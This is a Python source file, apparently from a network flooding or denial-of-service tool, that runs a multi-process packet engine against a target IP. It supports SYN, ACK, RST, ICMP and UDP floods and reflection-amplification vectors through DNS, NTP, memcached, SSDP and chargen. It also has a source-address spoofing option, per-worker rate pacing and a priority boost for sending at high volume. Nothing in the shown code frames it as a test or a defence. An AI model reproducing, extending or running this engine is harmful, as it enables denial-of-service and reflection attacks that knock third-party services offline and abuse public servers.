"""Multi-process packet runner.

Each worker owns a socket and a pre-built frame pool. Pacing is per-worker
(``rate / workers``) so the requested aggregate rate is honoured even when the
machine can send much faster. The parent only aggregates shared counters and
bridges :class:`core.session.Session` stop requests to the workers.
"""

from __future__ import annotations

import asyncio
import multiprocessing as mp
import os
import socket
import time
import traceback
from dataclasses import dataclass, field
from typing import Any

from core.session import Session
from engines.packet.sinks import SinkConfig, error_is_blocking, make_sink

AMP_SERVICES = {"dns": 53, "ntp": 123, "memcached": 11211, "ssdp": 1900, "chargen": 19}
RAW_VECTORS = {"syn", "ack", "rst", "icmp"} | set(AMP_SERVICES)


@dataclass
class PacketJob:
    vector: str
    target_ip: str
    port: int = 0
    rate: int = 1000
    workers: int = 2
    batch: int = 0
    duration: float = 0.0
    max_packets: int = 0
    spoof: bool = False
    source_ip: str | None = None
    payload_size: int = 64
    pool_size: int = 16384
    seed: int = field(default_factory=lambda: int.from_bytes(os.urandom(4), "big"))
    qname: str = ""

    def normalized(self) -> PacketJob:
        self.vector = self.vector.lower()
        if self.vector not in RAW_VECTORS | {"udp"}:
            raise ValueError(f"unsupported packet vector: {self.vector}")
        if self.vector in AMP_SERVICES and not self.port:
            self.port = AMP_SERVICES[self.vector]
        if self.vector in {"syn", "ack", "rst", "udp"} and not self.port:
            raise ValueError("port is required")
        self.rate = max(1, int(self.rate))
        self.workers = max(1, min(int(self.workers), 64, max(1, self.rate // 50) + 1))
        if self.batch <= 0:
            self.batch = max(1, min(1024, int(self.rate / self.workers / 20)))
        self.batch = max(1, min(int(self.batch), 1024))
        self.payload_size = max(0, min(int(self.payload_size), 1400))
        self.pool_size = max(self.batch * 2, min(int(self.pool_size), 262144))
        if self.max_packets < 0:
            self.max_packets = 0
        return self


def _worker(
    config: SinkConfig,
    index: int,
    packets: Any,
    attempts: Any,
    errors: Any,
    sent_bytes: Any,
    ready: Any,
    ready_count: Any,
    start: Any,
    stop: Any,
    share: int,
) -> None:
    try:
        cpus = os.cpu_count() or 1
        try:
            os.sched_setaffinity(0, {index % cpus})
        except (AttributeError, OSError):
            pass
        try:
            os.nice(-5)
        except OSError:
            pass

        sink = make_sink(config)
        sink.open()
        local = 0
        cursor = (index * 7919) % sink.window
        ready_count.value += 1
        ready.set()
        if not start.wait(30):
            sink.close()
            return
        deadline = time.monotonic()
        while not stop.is_set():
            if share and local >= share:
                break
            count = min(config.batch, share - local) if share else config.batch
            sent, errno = sink.send(cursor, count)
            cursor = (cursor + count) % sink.window
            attempts[index] += count
            if sent:
                packets[index] += sent
                sent_bytes[index] += sent * max(1, sink.bytes_per_packet)
            if sent < count:
                errors[index] += count - sent
                if errno and not error_is_blocking(errno):
                    print("send error", index, errno, sent, count, flush=True)
                if errno and not error_is_blocking(errno):
                    time.sleep(0.001)
            local += count
            deadline += count / max(1.0, config.rate)
            now = time.monotonic()
            delay = deadline - now
            if delay > 0:
                time.sleep(delay)
            elif delay < -0.1:
                deadline = now
        sink.close()
    except Exception as exc:  # pragma: no cover - child crash is asserted by parent
        errors[index] += 1
        ready.set()
        stop.set()
        print(f"packet worker {index} failed: {exc}\n{traceback.format_exc()}", flush=True)


async def run_job(session: Session, job: PacketJob) -> dict[str, Any]:
    job = job.normalized()
    if job.vector in RAW_VECTORS:
        from utils.packet import PacketCrafter

        ok, reason = PacketCrafter.ensure_privileges()
        if not ok:
            session.fail(reason)
            return {"ok": False, "reason": reason}

    ctx = mp.get_context("fork")
    packets = ctx.Array("Q", job.workers, lock=False)
    attempts = ctx.Array("Q", job.workers, lock=False)
    errors = ctx.Array("Q", job.workers, lock=False)
    sent_bytes = ctx.Array("Q", job.workers, lock=False)
    ready = ctx.Event()
    ready_count = ctx.Value("i", 0, lock=False)
    start = ctx.Event()
    stop = ctx.Event()
    base, remainder = divmod(job.max_packets, job.workers) if job.max_packets else (0, 0)

    processes: list[Any] = []
    for index in range(job.workers):
        share = base + (1 if index < remainder else 0)
        config = SinkConfig(
            vector=job.vector,
            target_ip=job.target_ip,
            port=job.port,
            source_ip=job.source_ip,
            spoof=job.spoof,
            payload_size=job.payload_size,
            pool_size=job.pool_size,
            batch=job.batch,
            seed=job.seed + index * 104729,
            rate=job.rate / job.workers,
            qname=job.qname,
        )
        process = ctx.Process(
            target=_worker,
            args=(config, index, packets, attempts, errors, sent_bytes, ready, ready_count, start, stop, share),
            daemon=True,
        )
        process.start()
        processes.append(process)

    started = time.monotonic()
    try:
        ready_deadline = started + 10
        while ready_count.value < job.workers and not stop.is_set():
            if any(process.exitcode not in (None, 0) for process in processes):
                break
            if time.monotonic() > ready_deadline or stop.is_set():
                session.fail("packet workers failed to start")
                return {"ok": False, "reason": "start timeout"}
            await asyncio.sleep(0.02)
        if ready_count.value < job.workers:
            session.fail("packet workers failed to become ready")
            return {"ok": False, "reason": "start timeout"}
        start.set()

        last_printed = 0
        while not session.is_stopped:
            session.stats.requests_attempted = sum(attempts)
            session.stats.packets_sent = sum(packets)
            session.stats.packets_local_sent = sum(packets)
            session.stats.errors = sum(errors)
            session.stats.bytes_sent = sum(sent_bytes)
            elapsed = time.monotonic() - started
            if job.duration and elapsed >= job.duration:
                session.stop()
                break
            if job.max_packets and sum(attempts) >= job.max_packets:
                session.stop()
                break
            if not any(process.is_alive() for process in processes):
                session.fail(f"all packet workers exited early (errors={sum(errors)})")
                break
            alive = sum(1 for process in processes if process.is_alive())
            if alive != last_printed:
                last_printed = alive
            await asyncio.sleep(0.05)
    finally:
        stop.set()
        for process in processes:
            process.join(timeout=2)
        for process in processes:
            if process.is_alive():
                process.terminate()
        for process in processes:
            process.join(timeout=1)

    session.stats.requests_attempted = sum(attempts)
    session.stats.packets_sent = sum(packets)
    session.stats.packets_local_sent = sum(packets)
    session.stats.errors = sum(errors)
    session.stats.bytes_sent = sum(sent_bytes)
    return {
        "ok": True,
        "packets": sum(packets),
        "attempts": sum(attempts),
        "errors": sum(errors),
        "bytes": sum(sent_bytes),
        "worker_exitcodes": [process.exitcode for process in processes],
    }


def make_job(**kwargs: Any) -> PacketJob:
    return PacketJob(**kwargs)


def split_target(target: str, default_port: int) -> tuple[str, int]:
    from urllib.parse import urlsplit

    parsed = urlsplit(target if "://" in target else f"//{target}")
    host = parsed.hostname or target
    return host, parsed.port or default_port


def resolve_ipv4(host: str) -> str:
    try:
        return socket.gethostbyname(host)
    except OSError as exc:
        raise ValueError(f"cannot resolve {host}: {exc}") from exc
